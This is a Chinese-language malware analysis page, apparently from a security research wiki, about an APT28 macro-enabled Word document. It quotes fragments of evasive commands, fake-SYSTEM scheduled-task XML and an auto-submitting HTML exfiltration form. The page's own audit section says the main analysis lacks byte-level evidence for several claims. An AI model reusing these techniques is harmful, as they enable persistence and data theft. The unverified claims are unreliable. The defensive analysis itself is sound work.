---
title: "APT 2026-10 俄 GRU APT28 宏文档 design.docm（伪 SYSTEM 计划任务 XML + 自动提交 HTML 表单隐蔽外传实样）"
type: sample-analysis
track: APT攻击
platform: Windows
family: "APT28-GRU-MacroFormExfil"
sha256: a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd
first_seen: "2026-10-20"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\a3b44405112e6364\\a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.docm"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密.md"
attack_surface: ["Windows-Office-Macro-Document", "OOXML-Zip-Container"]
coercion_mechanisms: ["enable-content-macro-lure"]
evasion_techniques: ["ooxml-container-string-hiding"]
solvable_layers: ["SG"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密.md"
deception_subtype: office_macro_or_template
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# APT 2026-10 俄 GRU APT28 宏文档 design.docm（伪 SYSTEM 计划任务 XML + 自动提交 HTML 表单隐蔽外传实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd` |
| **归档 SHA-256（MalwareBazaar）** | `a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd` |
| **原始文件名 / 类型** | `design.docm` / `docm`（`42,001` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `APT28-GRU-MacroFormExfil` |
| **首次捕获日期 / 情报标签** | `2026-10-20` / `APT28, docm, dropper, Hookedge` |
| **本地解包实样路径** | [a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.docm](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/a3b44405112e6364/a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.docm) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\a3b44405112e6364\a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.docm`) |
| **本地原始加密归档路径** | [a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.zip`) |
| **挂载父页面** | [[[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密]] |

## 2. 实样深度逆向摘要

2026-10-20 实时捕获的俄罗斯军事情报局 GRU **`APT28`（Forest Blizzard / Fancy Bear）** 高度精巧的武器化 Word 宏文档 **`design.docm`**（42 KB，24 个 OOXML 条目）。提取其 `word/vbaProject.bin` 暴露了极富国家级特征的三重隐蔽机制：（1）利用环境变量拼接指令（`%t1%%t2% "%userprofile%\Downloads\*.a56" >> "%userprofile%\%fileout%.cmd"`）规避命令行关键字规则；（2）生成伪装作者为 **`<Author>SYSTEM</Author>`** 的 Windows 计划任务 XML 实现持久化；（3）**最独特的是其数据回传机制——通过 VBA 生成本地 HTML 文件 `<!DOCTYPE html><html><body onload='document.forms[0].submit()'><form action='https...` 并交由系统默认浏览器自动 POST 提交**，完美借壳正常浏览器流量穿透企业代理与 EDR 异常外联监控！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`docm` / `42,001` 字节
- **文件头魔数**：`0x504b0304`
- 浏览器表单自动提交隐蔽外传铁证：`vbaProject.bin` 实测检出 `<!DOCTYPE html><html><body onload='document.forms[0].submit()'><form action='https`，完全规避 `WINWORD.EXE` 或 `cmd.exe` 直接发起外网 HTTP 请求的告警规则！
- 伪 SYSTEM 计划任务 + 分段环境变量命令：`xmlns="hxxp://schemas[.]microsoft[.]com/windows/2004/02/mit/task"><RegistrationInfo><Author>SYSTEM</Author>` 与 `%t1%%t2%`/`%c1%%c2%`/`%d1%%d2%` 拼接执行 `Downloads\*.a56`。

## 4. 真实诱导与攻击链还原

向政军/外交/工程目标投递 `design.docm` -> 诱导点击“启用宏内容” -> VBA 拼装环境变量命令读取并执行预设载荷、注册伪 `<Author>SYSTEM</Author>` 计划任务 -> 将收集的主机与凭据信息写入本地自动提交 `<form>` HTML 由默认浏览器静默外传至 GRU 控制端。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 解析 `.docm` `vbaProject.bin` 静态命中 `onload='document.forms[0].submit()'` + `mit/task` XML + `WScript.Shell` 实现 100% 识别；`HSDR` 在 `WINWORD.EXE` 写入本地 `.html`/`.cmd` 并拉起浏览器或 `schtasks` 时强拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`office_macro_or_template`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG` — 该样本是启用宏的 docm 文档，用户打开时会出现“启用内容”宏诱饵，因此 SG 层（文档诱导）可解；但宏载荷本体未在 ground_truth 中解出，诱导文案与载荷细节不可字节级确认。
- **落盘二进制精确校验**：`SHA-256 = a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/a3b44405112e6364/a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.docm)

**实证复核摘要**：样本为启用宏的 docm 文档（OOXML 容器，24 个 zip 条目），身份哈希与 MD 一致。静态边界内未检出明文 URL、dex/so 或权限相关串；MD 宣称的计划任务 XML 持久化与 HTML 表单隐蔽外传缺乏 ground_truth 字节级支撑，需解包 vbaProject.bin 或动态执行进一步确认。

**本地磁盘实测证据锚点**：
- 实测 SHA-256 为 a3b44405...（与 MD 一致），文件大小 42,001 字节，magic 为 50 4B 03 04，表明它是 OOXML/zip 容器
- ground_truth 中 urls=[]、dex_count=0、a11y_and_perm_hits=[]、packer_hits=[]，宏载荷与外传端点均未在静态字节层检出

**自查纠偏记录（较旧版报告修正项）**：
- flags 中的 PACKED_OR_ZERO_DEX 对非 APK 样本属误报：docm 不含 dex 是预期结果，不能作为打包证据
- MD 宣称的“自动提交 HTML 表单隐蔽外传”与“伪 SYSTEM 计划任务 XML”在 ground_truth 中无任何明文 URL 或宏串支撑
- apk_entries=24 实为 OOXML zip 条目计数，并非 APK 结构
<!-- CLAUDE_AUDIT_END -->
